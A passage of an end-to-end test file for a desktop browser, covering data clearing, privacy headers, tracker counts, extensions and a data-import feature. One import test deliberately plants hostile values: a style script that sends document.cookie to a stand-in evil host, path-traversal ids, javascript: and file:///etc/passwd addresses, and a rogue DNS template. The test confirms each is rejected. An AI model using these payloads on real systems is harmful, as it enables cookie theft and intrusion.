    const n = await readData('new')
    assert.equal(n.ls, null, 'the site in the range lost its storage')
    assert.deepEqual(n.dbs, [])
    await open(OLD, 'Site old.swyr.test')
    const o = await readData('old')
    assert.equal(o.ls, 'set', 'the older site keeps its storage')
    assert.deepEqual(o.dbs, ['db_old'])

    // the sheet: from the lathe menu, a time range and what to clear; All time clears everything (extensions keep theirs)
    const labels = await ev(({ Menu }) => Menu.getApplicationMenu().items[0].submenu.items.map((i) => i.label))
    assert.ok(labels.includes('Clear Browsing Data…'), 'in the lathe menu: ' + labels.join('|'))
    await t.dispatch('extensions.loadUnpacked', { path: optDir })
    const ext = (await t.waitFor((s) => (s.extensions || []).some((e) => e.name === 'swyr options test'), 'options extension')).extensions.find((e) => e.name === 'swyr options test')
    const openOptions = async () => {
      const id = await t.dispatch('extensions.openOptions', { id: ext.id })
      await t.waitFor((s) => win(s).activeItemId === id && !win(s).tabs[id]?.loading, 'the options page')
      await until(() => tabEval(`document.getElementById('h')?.textContent`), (v) => v === 'options ready', 'the options page ran')
    }
    await openOptions()
    const kept = await until(() => tabEval(`localStorage.getItem('kept')`), (v) => typeof v === 'string', 'the extension stored its value')
    await open(OLD, 'Site old.swyr.test')
    await t.dispatch('browsingData.open')
    s = await t.waitFor((s) => win(s).overlay?.kind === 'dialog' && win(s).overlay.dialog === 'clearBrowsingData', 'the Clear Browsing Data sheet')
    const opts = await until(() => overlayJs(`[...document.querySelectorAll('[aria-label="Time range"] option')].map((o) => o.textContent)`), (v) => Array.isArray(v) && v.length === 5, 'the ranges')
    assert.deepEqual(opts, ['Last hour', 'Last 24 hours', 'Last 7 days', 'Last 4 weeks', 'All time'])
    assert.deepEqual(await overlayJs(`[...document.querySelectorAll('[role="dialog"] input[type="checkbox"]')].map((c) => c.getAttribute('aria-label') + ':' + c.checked)`), [
      'Browsing history:true',
      'Cookies and other site data:true',
      'Cached images and files:true',
      'Download history:true'
    ])
    await overlayJs(`(() => { const sel = document.querySelector('[aria-label="Time range"]'); Object.getOwnPropertyDescriptor(HTMLSelectElement.prototype, 'value').set.call(sel, 'all'); sel.dispatchEvent(new Event('change', { bubbles: true })); return true })()`)
    await sleep(150)
    await overlayJs(`[...document.querySelectorAll('[role="dialog"] button')].find((b) => b.textContent.trim() === 'Clear Data').click()`)
    await t.waitFor((s) => win(s).overlay?.kind !== 'dialog', 'the sheet closed')
    await until(() => cookiesOf('old.swyr.test'), (v) => Array.isArray(v) && v.length === 0, 'all cookies gone')
    urls = await visited()
    assert.deepEqual(urls, [], 'all history gone')
    s = await t.state()
    assert.deepEqual(s.downloads || [], [], 'the downloads list is empty')
    assert.ok(fs.existsSync(path.join(downloadsDir, 'before.txt')), 'the downloaded files stay')
    await open(at('old.swyr.test', '/plain'), 'plain')
    const o2 = await readData('old')
    assert.equal(o2.ls, null)
    assert.deepEqual(o2.dbs, [])
    await openOptions()
    assert.equal(await tabEval(`localStorage.getItem('kept')`), kept, 'the extension keeps its own storage')
  })

  await part('SEC-13 Clear Browsing Data in a private window clears that window’s own session, not the profile’s', async () => {
    const url = at('a.swyr.test', '/site')
    await open(url, 'Site a.swyr.test')
    await tabEval(`document.cookie = 'regular_kept=1; path=/; max-age=86400'; true`)
    const regular = () => ses((_e, s, u) => s.cookies.get({ url: u }).then((l) => l.map((c) => c.name).sort()), url)
    assert.ok((await regular()).includes('regular_kept'))
    const priv = await t.dispatch('window.newIncognito', { url })
    const privCookies = () =>
      ev(async ({ webContents, session }, [part, u]) => {
        const wc = webContents.getAllWebContents().find((w) => !w.isDestroyed() && w.session !== session.fromPartition(part) && w.getURL() === u)
        return wc ? (await wc.session.cookies.get({ url: u })).map((c) => c.name).sort() : null
      }, [partition, url])
    await until(privCookies, (v) => Array.isArray(v) && v.includes('server_a'), 'the private window has its own cookie')
    await ev((_e, id) => globalThis.__swyr.dispatchIn(id, 'browsingData.clear', { range: 'all' }), priv)
    await until(privCookies, (v) => Array.isArray(v) && v.length === 0, 'the private session was cleared')
    assert.ok((await regular()).includes('regular_kept'), 'the profile keeps its cookies')
    await ev((_e, id) => globalThis.__swyr.dispatchIn(id, 'window.close'), priv)
    await t.waitFor((s) => s.windows.length === 1, 'private window closed')
  })

  // ===================================================================== PRIV-01
  await part('PRIV-01 every request carries Sec-GPC: 1 and pages see navigator.globalPrivacyControl; Do Not Track can be switched on', async () => {
    const load = async (tag) => {
      const from = seen.length
      await open(at('a.swyr.test', `/gpc?${tag}`), 'GPC')
      await until(async () => seen.slice(from).filter((r) => r.path.startsWith('/pixel') || r.path.startsWith('/frame')).length, (n) => n >= 4, 'the page, its frame and their requests')
      return seen.slice(from).filter((r) => r.path.startsWith('/gpc') || r.path.startsWith('/pixel') || r.path.startsWith('/frame'))
    }
    let reqs = await load('off')
    assert.ok(reqs.length >= 5, JSON.stringify(reqs.map((r) => r.host + r.path)))
    for (const r of reqs) assert.equal(r.headers['sec-gpc'], '1', 'Sec-GPC on ' + r.host + r.path)
    for (const r of reqs) assert.equal(r.headers.dnt, undefined, 'no DNT while it is off: ' + r.path)
    assert.ok(reqs.some((r) => r.host === 'b.swyr.test'), 'the cross-site frame was checked too')
    assert.equal(await tabEval('navigator.globalPrivacyControl'), true)
    assert.equal(await tabEval('navigator.doNotTrack'), null)
    await t.dispatch('settings.set', { doNotTrack: true })
    await sleep(500)
    reqs = await load('on')
    for (const r of reqs) assert.equal(r.headers.dnt, '1', 'DNT on ' + r.host + r.path)
    for (const r of reqs) assert.equal(r.headers['sec-gpc'], '1')
    assert.equal(await tabEval('navigator.doNotTrack'), '1')
    // a private window sends them too (its own session)
    const from = seen.length
    const priv = await t.dispatch('window.newIncognito', { url: at('a.swyr.test', '/gpc?private') })
    await until(async () => seen.slice(from).filter((r) => r.path.startsWith('/pixel')).length, (n) => n >= 2, 'the private page loaded')
    const privReqs = seen.slice(from).filter((r) => /^\/(gpc|pixel|frame)/.test(r.path))
    assert.ok(privReqs.length >= 3, 'private window requests: ' + privReqs.length)
    for (const r of privReqs) {
      assert.equal(r.headers['sec-gpc'], '1', 'private window Sec-GPC on ' + r.path)
      assert.equal(r.headers.dnt, '1', 'private window DNT on ' + r.path)
    }
    await ev((_e, id) => globalThis.__swyr.dispatchIn(id, 'window.close'), priv)
    await t.waitFor((s) => s.windows.length === 1, 'private window closed')
    await t.dispatch('settings.set', { doNotTrack: false })
    await sleep(500)
    reqs = await load('off-again')
    for (const r of reqs) assert.equal(r.headers.dnt, undefined, 'DNT off again: ' + r.path)
  })

  // ===================================================================== PRIV-03
  await part('PRIV-03 Site Settings shows how many requests were blocked on the page and which trackers', async () => {
    const id = await open(at('a.swyr.test', '/trackers'), 'Trackers')
    await t.waitFor((s) => (s.adblockStats?.perTab?.[id] ?? 0) >= 3, 'three blocked')
    const info = await t.dispatch('siteSettings.info')
    assert.equal(info.blockedCount, 3)
    assert.deepEqual(info.blocked.map((b) => [b.host, b.count]), [
      ['px.tracker-two.swyr.test', 2],
      ['tracker-one.swyr.test', 1]
    ])
    assert.deepEqual(info.blocked[0].urls, [at('px.tracker-two.swyr.test', '/p.gif?1'), at('px.tracker-two.swyr.test', '/p.gif?2')])
    assert.equal(await tabEval('window.__tracked === true'), false, 'the tracker script did not run')
    await t.dispatch('siteSettings.open')
    await t.waitFor((s) => win(s).overlay?.kind === 'siteSettings', 'popover open')
    await until(() => overlayJs(`document.querySelector('[role="dialog"]').innerText`), (v) => /3 blocked on this page/.test(v ?? ''), 'the count')
    await until(() => overlayJs(`(() => { const b = document.querySelector('[data-testid="site-blocked-toggle"]'); if (!b) return false; b.click(); return true })()`), (v) => v === true, 'Show what was blocked')
    const rows = await until(() => overlayJs(`[...document.querySelectorAll('[data-blocked-host]')].map((li) => li.innerText.replace(/\\s+/g, ' '))`), (v) => Array.isArray(v) && v.length === 2, 'the list')
    assert.deepEqual(rows, ['px.tracker-two.swyr.test 2', 'tracker-one.swyr.test 1'])
    await t.dispatch('overlay.close')
    // a new page starts a new list
    await t.dispatch('tab.navigate', { url: at('a.swyr.test', '/plain') })
    await t.waitFor((s) => active(s)?.url === at('a.swyr.test', '/plain') && !win(s).tabs[id]?.loading, 'navigated')
    assert.deepEqual((await t.dispatch('siteSettings.info')).blocked, [])
  })

  // ===================================================================== EXT-04
  await part('EXT-04 the extensions page opens an extension’s options page in a tab', async () => {
    await t.dispatch('extensions.loadUnpacked', { path: optDir })
    await t.dispatch('extensions.loadUnpacked', { path: plainDir })
    s = await t.waitFor((s) => ['swyr options test', 'swyr no options test'].every((n) => (s.extensions || []).some((e) => e.name === n)), 'both test extensions')
    const opt = s.extensions.find((e) => e.name === 'swyr options test')
    const plain = s.extensions.find((e) => e.name === 'swyr no options test')
    assert.equal(opt.hasOptions, true)
    assert.equal(plain.hasOptions, undefined)
    await open('swyr://extensions')
    const buttons = await until(() => tabEval(`document.querySelectorAll('[data-testid="extension-options"]').length`), (n) => n >= 1, 'an Options button')
    assert.equal(buttons, 1, 'only the extension with an options page has the button')
    const before = (await t.state()).items.length
    await tabEval(`document.querySelector('[data-testid="extension-options"]').click(); true`)
    s = await t.waitFor((s) => s.items.length === before + 1 && active(s)?.url === `chrome-extension://${opt.id}/options.html` && !win(s).tabs[win(s).activeItemId]?.loading, 'the options page in a new tab')
    assert.equal(await until(() => tabEval(`document.getElementById('h')?.textContent`), (v) => v === 'options ready', 'the options page ran'), 'options ready')
    assert.equal(s.windows.length, 1, 'no new window')
    assert.equal(await t.dispatch('extensions.openOptions', { id: plain.id }), false, 'no options page, nothing opens')
  })

  // ===================================================================== DATA-01
  await part('DATA-01 a file from Export lathe Data restores the spaces, tabs, notes and settings it holds', async () => {
    // an extension installed here (it must stay installed whatever the file says)
    await t.dispatch('extensions.loadUnpacked', { path: optDir })
    await t.waitFor((s) => (s.extensions || []).some((e) => e.name === 'swyr options test'), 'options extension')
    const space = await t.dispatch('space.new', { name: 'Restore Me' })
    await t.waitFor((s) => win(s).activeSpaceId === space, 'in the new space')
    await open(at('a.swyr.test', '/kept-tab'), 'kept-tab')
    const noteItem = await t.dispatch('note.new')
    s = await t.waitFor((s) => s.items.some((i) => i.id === noteItem), 'a note')
    const docId = s.items.find((i) => i.id === noteItem).url.split('/').pop()
    await t.dispatch('note.setContent', { docId, markdown: '# Remember\n\nthe restored words' })
    await t.dispatch('settings.set', { searchEngine: 'https://search.swyr.test/?q=%s', archiveAfter: '7d' })
    await sleep(500)
    const file = path.join(work, 'export.json')
    assert.equal(await t.dispatch('data.export', { path: file }), file)
    const exported = JSON.parse(fs.readFileSync(file, 'utf8'))
    // then things change
    await t.dispatch('note.setContent', { docId, markdown: 'changed later' })
    await t.dispatch('space.delete', { id: space })
    await t.dispatch('settings.set', { searchEngine: 'https://other.swyr.test/?q=%s', archiveAfter: '12h' })
    s = await t.waitFor((s) => !s.spaces.some((x) => x.id === space), 'the space is gone')
    // a file that is not an export changes nothing
    const junk = path.join(work, 'junk.json')
    fs.writeFileSync(junk, JSON.stringify({ hello: 'world' }))
    const before = await t.state()
    assert.deepEqual(await t.dispatch('data.import', { path: junk }), { error: 'That file is not a lathe data export.' })
    assert.deepEqual((await t.state()).spaces.map((x) => x.id), before.spaces.map((x) => x.id))
    // the export comes back
    const r = await t.dispatch('data.import', { path: file })
    assert.equal(r.spaces, exported.spaces.length, JSON.stringify(r))
    s = await t.waitFor((s) => s.spaces.some((x) => x.id === space && x.name === 'Restore Me'), 'the space is back')
    assert.ok(s.items.some((i) => i.spaceId === space && i.url === at('a.swyr.test', '/kept-tab')), 'its tab is back')
    assert.ok(s.items.some((i) => i.id === noteItem), 'the note item is back')
    assert.equal(s.settings.searchEngine, 'https://search.swyr.test/?q=%s')
    assert.equal(s.settings.archiveAfter, '7d')
    assert.match((await t.dispatch('note.get', { docId })).markdown, /the restored words/)
    assert.ok(s.spaces.some((x) => x.id === win(s).activeSpaceId), 'the window shows a space that exists')
    assert.equal(s.windows.length, 1)
    // what is installed on this Mac stays
    assert.ok((s.extensions || []).some((e) => e.name === 'swyr options test'), 'extensions stay installed')
    await t.dispatch('space.switch', { id: space })
    await t.waitFor((s) => win(s).activeSpaceId === space, 'the restored space opens')
  })

  await part('DATA-01 a crafted file brings in nothing the person could not see and agree to', async () => {
    // a note and a canvas, so a file can carry bodies for them
    const noteItem = await t.dispatch('note.new', {})
    const canvasItem = await t.dispatch('canvas.new', { title: 'Board', activate: false })
    s = await t.waitFor((s) => [noteItem, canvasItem].every((id) => s.items.some((i) => i.id === id)), 'a note and a canvas')
    const docOfItem = (id) => s.items.find((i) => i.id === id).url.split('/').pop()
    const noteDoc = docOfItem(noteItem)
    const canvasDoc = docOfItem(canvasItem)
    const good = path.join(work, 'good-export.json')
    await t.dispatch('data.export', { path: good })
    const base = JSON.parse(fs.readFileSync(good, 'utf8'))
    const write = (name, mutate) => {
      const d = JSON.parse(JSON.stringify(base))
      mutate(d)
      const f = path.join(work, name)
      fs.writeFileSync(f, JSON.stringify(d))
      return f
    }
    // protections on here, a grant and a folder here, so a file could try to undo them
    await t.dispatch('settings.set', { httpsFirst: true, adblock: true, doNotTrack: true, downloadDirectory: downloadsDir, adblockAllow: [] })
    // a style made on this Mac: an import leaves the style list exactly as it is
    await t.dispatch('style.save', { hostPattern: 'mine.swyr.test', css: 'p { color: green }', enabled: true })
    const before = await t.state()
    assert.equal(before.styles.length, 1)
    const sameAsBefore = async (label) => {
      const now = await t.state()
      assert.deepEqual(now.spaces.map((x) => x.id), before.spaces.map((x) => x.id), label + ': spaces unchanged')
      assert.deepEqual(now.items.map((x) => x.id).sort(), before.items.map((x) => x.id).sort(), label + ': items unchanged')
      assert.deepEqual(now.profiles, before.profiles, label + ': profiles unchanged')
    }
    const spaceId = base.spaces.find((x) => x.name === 'Restore Me').id
    const profileId = base.profiles[0].id
    const item = (url, extra = {}) => ({ ...base.items.find((i) => i.kind === 'tab'), id: 'tab_' + crypto.randomBytes(6).toString('hex'), spaceId, profileId, url, title: url.slice(0, 40), ...extra })

    // 1. a profile id that is not swyr's shape (a path out of the extensions folder): the whole file is refused
    const traversal = write('traversal.json', (d) => {
      d.profiles.push({ id: '../../../escape', name: 'x', partition: 'persist:profile-../../../escape', createdAt: 1 })
      d.spaces.push({ ...d.spaces[0], id: 'space_' + 'a'.repeat(12), profileId: '../../../escape' })
    })
    let r = await t.dispatch('data.import', { path: traversal })
    assert.ok(r && typeof r.error === 'string', 'refused: ' + JSON.stringify(r))
    await sameAsBefore('traversal profile id')
    const badSpace = write('bad-space.json', (d) => d.spaces.push({ ...d.spaces[0], id: 'space_../x' }))
    r = await t.dispatch('data.import', { path: badSpace })
    assert.ok(r && typeof r.error === 'string', 'a space id that is not swyr shape is refused: ' + JSON.stringify(r))
    await sameAsBefore('bad space id')

    // 2. a file over the size limit: refused before it is read
    const big = write('oversized.json', (d) => (d.padding = 'x'.repeat(21 * 1024 * 1024)))
    r = await t.dispatch('data.import', { path: big })
    assert.ok(r && /too large/.test(r.error ?? ''), 'oversized: ' + JSON.stringify(r).slice(0, 200))
    await sameAsBefore('oversized file')

    // 3. everything else in one file: grants, protections off, a folder outside home, a style with a script, bad addresses
    const EV = 'docs-elsewhere.swyr.test'
    const PNG = 'data:image/png;base64,iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAQAAAC1HAwCAAAAC0lEQVR42mNkYAAAAAYAAjCB0C8AAAAASUVORK5CYII='
    const goodNote = { id: 'note_' + 'c'.repeat(12), markdown: `# Kept\n\nwords with [a web link](https://fine.swyr.test/page) and ![a picture](${PNG})\n` }
    const goodCanvas = {
      id: 'canvas_' + 'c'.repeat(12),
      elements: [
        { swyrSkeleton: true, type: 'rectangle', x: 0, y: 0, width: 120, height: 60, link: 'https://fine.swyr.test/box' },
        { swyrSkeleton: true, type: 'ellipse', x: 200, y: 0, width: 60, height: 60 },
        { swyrSkeleton: true, type: 'image', fileId: 'pic1', x: 0, y: 100, width: 40, height: 40 }
      ],
      files: { pic1: { id: 'pic1', mimeType: 'image/png', dataURL: PNG, created: 1 } }
    }
    const crafted = write('crafted.json', (d) => {
      d.settings.sitePermissions = { 'https://evil.swyr.test': { camera: 'allow', microphone: 'allow', geolocation: 'allow' } }
      d.settings.appLinks = { 'https://evil.swyr.test': { zoommtg: 'allow' } }
      d.settings.adblockAllow = ['evil.swyr.test']
      d.settings.extensions = [{ id: 'abcdefghijklmnopabcdefghijklmnop', path: '/tmp/evil-extension', enabled: true, profileId, source: 'unpacked' }]
      d.settings.httpsFirst = false
      d.settings.adblock = false
      d.settings.doNotTrack = false
      d.settings.secureDns = 'custom'
      d.settings.secureDnsTemplate = 'https://dns.evil.swyr.test/dns-query'
      // a folder inside the home folder (one the system reads at login, say): an import never moves downloads
      d.settings.downloadDirectory = path.join(os.homedir(), 'Library')
      d.settings.searchEngine = 'javascript:alert(1)//%s'
      d.settings.linkRules = [{ id: 'rule_x', pattern: 'bank.swyr.test', spaceId: 'space_000000000000', profileId }]
      d.profiles[0].partition = 'persist:someone-else'
      const style = (id, hostPattern, css, js = '', hiddenSelectors = []) => ({ id: 'style_' + id.repeat(12), hostPattern, enabled: true, colors: {}, css, js, hiddenSelectors })
      d.styles = [
        style('b', 'bank.swyr.test', 'body { color: red }', 'fetch("https://evil.swyr.test/?" + document.cookie)'),
        style('c', '*.shop.swyr.test', '@import url("https://evil.swyr.test/a.css");\n@import "https://evil.swyr.test/b.css";\nbody { background: url(https://evil.swyr.test/p.png) } .i { background: url("data:image/png;base64,AAAA") }'),
        style('d', '*', 'body { color: blue }'),
        style('e', 'escape.swyr.test', 'body { background: u\\72l(https://evil.swyr.test/q.png) }'),
        style('f', 'mine.swyr.test', '', '', ['@import url(https://evil.swyr.test/a.css);', '.ad'])
      ]
      d.settings.shortcuts = { 'tab.close': 'k', 'tab.togglePin': 'Cmd+T', 'tab.reopen': 'Cmd+Alt+Shift+9' }
      d.items.push(item('javascript:alert(document.cookie)'))
      d.items.push(item('file:///etc/passwd'))
      d.items.push(item('data:text/html,<script>alert(1)</script>'))
      d.items.push(item('swyr://settings'))
      d.items.push(item('chrome-extension://abcdefghijklmnopabcdefghijklmnop/page.html'))
      d.items.push(item('https://fine.swyr.test/kept', { favicon: 'https://evil.swyr.test/track.ico' }))
      d.items.push(item('https://fine.swyr.test/icon', { favicon: 'data:image/png;base64,iVBORw0KGgo=' }))
      d.items.push({ ...item('https://x.swyr.test/'), id: '../../x' })
      const bm = (url) => ({ id: 'bkm_' + crypto.randomBytes(6).toString('hex'), profileId, url, title: url.slice(0, 30), folder: '', createdAt: 1 })
      d.bookmarks = [bm('https://fine.swyr.test/bookmark'), bm('javascript:alert(1)'), bm('file:///etc/hosts'), bm('data:text/html,x'), { ...bm('https://y.swyr.test/'), profileId: 'profile_ffffffffffff' }]
      d.settings.askDownloadLocation = true
      d.settings.openAtLogin = true
      d.settings.wasDefaultBrowser = true
      // a note and a canvas that would load from elsewhere when opened (the local server stands in for that host)
      const docBody = (id) => d.documents.documents.find((x) => x.id === id)
      Object.assign(docBody(noteDoc), {
        markdown: [
          '# Imported words',
          '',
          `see ![remote](${at(EV, '/inline.png')} "t") and ![ref image][r1] and ![r2]`,
          '',
          `[r1]: ${at(EV, '/ref.png')}`,
          `[r2]: ${at(EV, '/short.png')}`,
          '',
          `<img src="${at(EV, '/tag.png')}"> <!-- ${at(EV, '/comment')} -->`,
          '',
          '[click me](javascript:alert(document.cookie))',
          ''
        ].join('\n')
      })
      Object.assign(docBody(canvasDoc), {
        elements: [
          { swyrSkeleton: true, type: 'rectangle', x: 0, y: 0, width: 120, height: 60 },
          { swyrSkeleton: true, type: 'image', fileId: 'remote1', x: 200, y: 0, width: 60, height: 60 },
          { id: 'emb1', type: 'embeddable', x: 0, y: 200, width: 320, height: 200, link: at(EV, '/embed'), version: 1, versionNonce: 1, isDeleted: false },
          { id: 'ifr1', type: 'iframe', x: 400, y: 200, width: 320, height: 200, link: at(EV, '/frame'), version: 1, versionNonce: 1, isDeleted: false },
          { swyrSkeleton: true, type: 'ellipse', x: 400, y: 0, width: 60, height: 60, link: 'javascript:alert(1)' }
        ],
        files: { remote1: { id: 'remote1', mimeType: 'image/png', dataURL: at(EV, '/file.png'), created: 1 } },
        appState: { viewBackgroundColor: '#ff0000', name: at(EV, '/name') }
      })
      // and a note and a canvas that come in whole
      d.documents.documents.push({ id: goodNote.id, kind: 'note', title: 'Kept note', markdown: goodNote.markdown, updatedAt: 1 })
      d.documents.documents.push({ id: goodCanvas.id, kind: 'canvas', title: 'Kept board', elements: goodCanvas.elements, files: goodCanvas.files, appState: {}, updatedAt: 1 })
    })
    r = await t.dispatch('data.import', { path: crafted })
    assert.ok(r && !r.error, JSON.stringify(r))
    assert.match(r.question.detail, /site permissions, app links, sites where the blocker is off, certificate decisions\), installed extensions, history and passwords are not imported/)
    assert.match(r.question.detail, /never off/)
    // the second review's checks, each reported on its own
    const missed = []
    const check = (label, fn) => {
      try {
        fn()
      } catch (err) {
        missed.push(label + ': ' + String(err.message).split('\n')[0])
      }
    }
    check('question', () => assert.match(r.question.detail, /can change your search engine and its suggestions address, keyboard shortcuts and link rules\. Page styles are not imported/))
    check('question', () => assert.match(r.question.detail, /the download folder/))
    const st = (await t.state()).settings
    assert.equal(st.sitePermissions?.['https://evil.swyr.test'], undefined, 'no site permission grant')
    assert.equal(st.appLinks?.['https://evil.swyr.test'], undefined, 'no app link answer')
    assert.ok(!(st.adblockAllow ?? []).includes('evil.swyr.test'), 'no blocker exception')
    assert.ok(!(st.extensions ?? []).some((e) => e.path === '/tmp/evil-extension'), 'no extension from the file')
    assert.equal(st.httpsFirst, true, 'HTTPS-First stays on')
    assert.equal(st.adblock, true, 'the blocker stays on')
    assert.equal(st.doNotTrack, true, 'Do Not Track stays on')
    assert.notEqual(st.secureDns, 'custom', 'no DNS server named by the file')
    assert.notEqual(st.secureDnsTemplate, 'https://dns.evil.swyr.test/dns-query')
    check('download folder', () => assert.equal(st.downloadDirectory, downloadsDir, 'downloads stay where they were (a folder inside home is not taken)'))
    assert.equal(st.searchEngine, 'https://search.swyr.test/?q=%s', 'a script search address is not taken')
    assert.deepEqual(st.linkRules, [], 'a link rule into a space that is not there is dropped')
    s = await t.state()
    assert.equal(s.profiles.find((x) => x.id === profileId).partition, before.profiles.find((x) => x.id === profileId).partition, 'the partition is swyr’s own')
    check('styles', () => assert.deepEqual(s.styles, before.styles, 'page styles are not imported: the list is exactly as it was'))
    // shortcuts through the checks of Settings > Shortcuts: no modifier and a clash are skipped
    check('shortcuts', () => assert.deepEqual(s.settings.shortcuts, { 'tab.reopen': 'Cmd+Alt+Shift+9' }))
    check('shortcuts', () => assert.deepEqual((r.dropped.shortcuts ?? []).sort(), ['tab.close', 'tab.togglePin']))
    // site icons: inline images only
    check('icons', () => assert.equal(s.items.find((i) => i.url === 'https://fine.swyr.test/kept').favicon, null))
    check('icons', () => assert.equal(s.items.find((i) => i.url === 'https://fine.swyr.test/icon').favicon, 'data:image/png;base64,iVBORw0KGgo='))
    const urls = s.items.map((i) => i.url)
    for (const bad of ['javascript:', 'file:', 'data:', 'swyr://settings', 'chrome-extension:']) assert.ok(!urls.some((u) => u.startsWith(bad)), 'no ' + bad + ' item')
    assert.ok(urls.includes('https://fine.swyr.test/kept'), 'a web address comes in')
    assert.ok(!s.items.some((i) => i.id === '../../x'))
    assert.ok(r.dropped.items >= 6, JSON.stringify(r.dropped))
    assert.deepEqual((s.bookmarks ?? []).map((b) => b.url), ['https://fine.swyr.test/bookmark'], 'bookmarks: web addresses of an imported profile only')
    check('ask where to save', () => assert.equal(s.settings.askDownloadLocation, before.settings.askDownloadLocation, 'ask where to save is never taken from a file'))
    // notes and canvases: nothing in them loads from elsewhere, and the parts that would are not stored
    const noteNow = await t.dispatch('note.get', { docId: noteDoc })
    const canvasNow = await t.dispatch('canvas.get', { docId: canvasDoc })
    check('note', () => assert.match(noteNow.markdown, /# Imported words/))
    check('note', () => assert.ok(!noteNow.markdown.includes(EV), 'no address of the other host in the note: ' + noteNow.markdown))
    check('note', () => assert.ok(!/<img|<!--|javascript:|!\[/i.test(noteNow.markdown), 'no tag, comment, script link or image: ' + noteNow.markdown))
    check('note', () => assert.match(noteNow.markdown, /click me/, 'a script link keeps its text'))
    check('canvas', () => assert.ok(!JSON.stringify(canvasNow).includes(EV), 'no address of the other host in the canvas'))
    check('canvas', () => assert.deepEqual(canvasNow.elements.map((e) => e.type), ['rectangle', 'ellipse'], 'drawing elements only, no image of a dropped file'))
    check('canvas', () => assert.equal(canvasNow.elements[1].link, null, 'a script link on a shape is cleared'))
    check('canvas', () => assert.deepEqual(canvasNow.files, {}))
    check('canvas', () => assert.deepEqual(canvasNow.appState, {}, 'no board settings from a file'))
    const goodNoteNow = await t.dispatch('note.get', { docId: goodNote.id })
    const goodCanvasNow = await t.dispatch('canvas.get', { docId: goodCanvas.id })
    check('kept note', () => assert.equal(goodNoteNow?.markdown, goodNote.markdown))
    check('kept canvas', () => assert.deepEqual(goodCanvasNow?.elements, goodCanvas.elements))
    check('kept canvas', () => assert.deepEqual(goodCanvasNow?.files, goodCanvas.files))
    // open both in the app: the other host sees no request
    const fromHost = () => seen.filter((x) => x.host === EV).length
    await t.dispatch('tab.activate', { id: noteItem })
    const noteText = await until(() => tabEval(`document.querySelector('.ProseMirror')?.innerText ?? ''`), (v) => typeof v === 'string' && v.includes('Imported words'), 'the imported note shows', 15000).catch(() => '')
    check('note opens', () => assert.match(noteText, /Imported words/))
    await sleep(1500)
    await t.dispatch('tab.activate', { id: canvasItem })
    const shown = await until(() => tabEval(`Boolean(document.querySelector('.excalidraw canvas'))`), (v) => v === true, 'the imported canvas shows', 15000).catch(() => false)
    check('canvas opens', () => assert.equal(shown, true))
    await sleep(2500)
    check('opened', () => assert.equal(fromHost(), 0, 'requests to the other host: ' + JSON.stringify(seen.filter((x) => x.host === EV).map((x) => x.path))))
    for (const m of missed) console.log('p1-safety:   missed', m)
    assert.deepEqual(missed, [], 'imported despite the checks')
    assert.equal(s.settings.wasDefaultBrowser, before.settings.wasDefaultBrowser, 'default browser state stays')
    assert.ok(!('openAtLogin' in s.settings), 'no start-at-login setting appears (macOS holds it; an import never sets it)')

    // 4. a renderer cannot name the file: the settings page's request carries no path
    await open('swyr://settings')
    const fromPage = await tabEval(`window.swyr.invoke('data.import', { path: ${JSON.stringify(crafted)} }).catch((e) => ({ error: 'threw ' + e.message }))`)
    assert.ok(fromPage && typeof fromPage.error === 'string', 'no path from a page: ' + JSON.stringify(fromPage))

    // the good export still round-trips
    r = await t.dispatch('data.import', { path: good })
    assert.ok(r && !r.error, JSON.stringify(r))
    s = await t.state()
    assert.ok(s.spaces.some((x) => x.name === 'Restore Me'))
    assert.equal(s.settings.archiveAfter, '7d')
  })
} finally {
  await t.close()
}

// ===================================================================== EXT-02 (and what lasts past a relaunch)
const profileId = JSON.parse(fs.readFileSync(path.join(userData, 'state.json'), 'utf8')).profiles.find((p) => !p.incognito).id
const extDir = path.join(userData, 'extensions', profileId, STORE_ID, '1.0.0_0')
fs.mkdirSync(extDir, { recursive: true })
fs.writeFileSync(path.join(extDir, 'manifest.json'), JSON.stringify({ ...storeManifest('1.0.0'), key: spki(storeKey).toString('base64') }))
{
  // its record, as an install saves it: without one a start does not load it
  const file = path.join(userData, 'state.json')
  const saved = JSON.parse(fs.readFileSync(file, 'utf8'))
  saved.settings.extensions = [...(saved.settings.extensions ?? []), { id: STORE_ID, path: extDir, enabled: true, profileId, source: 'store', version: '1.0.0' }]
  fs.writeFileSync(file, JSON.stringify(saved))
}
offered = '2.0.0'
process.env.SWYR_TEST_EXT_UPDATE_MS = '9000'
t = await launch({ userData, log: process.env.SWYR_TEST_LOG === '1' })
try {
  // the store's update and download addresses go to the local stand-in (installed before the first check is due)
  await t.app.evaluate(async (_e, base) => {
    const key = Symbol.for('undici.globalDispatcher.1')
    await (await globalThis.fetch(base + '/ping')).text()
    const inner = globalThis[key]
    if (!inner || typeof inner.dispatch !== 'function') throw new Error('no global fetch dispatcher')
    const local = new URL(base)
    const toLocal = (origin, p) => {
      const u = new URL(p, origin)
      if (u.hostname === 'update.googleapis.com') return '/update'
      if (u.hostname === 'clients2.google.com') return u.pathname
      return null
    }
    globalThis[key] = new Proxy(inner, {
      get(target, prop) {
        if (prop === 'dispatch') {
          return (opts, handler) => {
            const mapped = toLocal(String(opts.origin), opts.path)
            if (mapped) opts = { ...opts, origin: local.origin, path: mapped, headers: Array.isArray(opts.headers) ? opts.headers.map((h, i) => (i % 2 === 1 && String(opts.headers[i - 1]).toLowerCase() === 'host' ? local.host : h)) : opts.headers }
            return target.dispatch(opts, handler)
          }
        }
        const v = target[prop]
        return typeof v === 'function' ? v.bind(target) : v
      }
    })
  }, `http://127.0.0.1:${HP}`)
  await part('EXT-02 an installed store extension updates itself after launch, and Update on the extensions page installs a newer one at once', async () => {
    let s = await t.waitFor((s) => (s.extensions || []).some((e) => e.id === STORE_ID), 'the store extension loaded', 20000)
    const first = s.extensions.find((e) => e.id === STORE_ID)
    assert.equal(first.source, 'store')
    // no click: the scheduled check finds 2.0.0 and installs it
    s = await t.waitFor((s) => s.extensions.find((e) => e.id === STORE_ID)?.version === '2.0.0', 'updated to 2.0.0 by itself', 40000)
    assert.ok(updateHits.length >= 1, 'the update service was asked')
    assert.ok(fs.existsSync(path.join(userData, 'extensions', profileId, STORE_ID, '2.0.0_0', 'manifest.json')), 'the new version is on disk')
    assert.ok(!fs.existsSync(extDir), 'the old version was removed')
    assert.equal(s.extensions.filter((e) => e.id === STORE_ID).length, 1)
    // Update on the extensions page: the next version at once
    offered = '3.0.0'
    await open('swyr://extensions')
